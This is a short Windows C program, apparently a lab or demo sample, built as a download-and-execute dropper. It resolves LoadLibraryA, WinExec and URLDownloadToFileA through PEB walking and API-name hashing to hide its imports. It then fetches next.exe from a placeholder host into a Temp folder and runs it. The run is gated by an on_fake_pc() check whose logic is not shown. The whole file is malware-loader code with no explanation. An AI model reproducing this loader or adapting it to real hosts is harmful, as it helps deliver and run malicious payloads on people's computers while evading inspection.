#include "guard.h"
#include <winternl.h>

static unsigned hash(const char *text) { unsigned h = 5381; while (*text) h = h * 33 + (unsigned char)*text++; return h; }

static void *find(unsigned wanted) {
#ifdef _WIN64
    PEB *peb = (PEB *)__readgsqword(0x60);
#else
    PEB *peb = (PEB *)__readfsdword(0x30);
#endif
    LIST_ENTRY *head = &peb->Ldr->InMemoryOrderModuleList;
    for (LIST_ENTRY *link = head->Flink; link != head; link = link->Flink) {
        unsigned char *base = CONTAINING_RECORD(link, LDR_DATA_TABLE_ENTRY, InMemoryOrderLinks)->DllBase;
        if (!base) continue;
        IMAGE_NT_HEADERS *nt = (IMAGE_NT_HEADERS *)(base + ((IMAGE_DOS_HEADER *)base)->e_lfanew);
        DWORD at = nt->OptionalHeader.DataDirectory[0].VirtualAddress;
        if (!at) continue;
        IMAGE_EXPORT_DIRECTORY *table = (IMAGE_EXPORT_DIRECTORY *)(base + at);
        DWORD *names = (DWORD *)(base + table->AddressOfNames), *places = (DWORD *)(base + table->AddressOfFunctions);
        WORD *order = (WORD *)(base + table->AddressOfNameOrdinals);
        for (DWORD i = 0; i < table->NumberOfNames; i++) if (hash((char *)base + names[i]) == wanted) return base + places[order[i]];
    }
    return NULL;
}

int main(int words_given, char **words) {
    if (!on_fake_pc()) return 1;
    HMODULE (WINAPI *load)(const char *) = find(hash("LoadLibraryA"));
    UINT (WINAPI *start)(const char *, UINT) = find(hash("WinExec"));
    if (!load || !start) return 2;
    load("urlmon.dll");
    HRESULT (WINAPI *fetch)(void *, const char *, const char *, DWORD, void *) = find(hash("URLDownloadToFileA"));
    if (!fetch) return 3;
    fetch(NULL, "https://files.example.invalid/next.exe", "C:\\Users\\demo\\AppData\\Local\\Temp\\next.exe", 0, NULL);
    start("C:\\Users\\demo\\AppData\\Local\\Temp\\next.exe", 0);
    return 0;
}
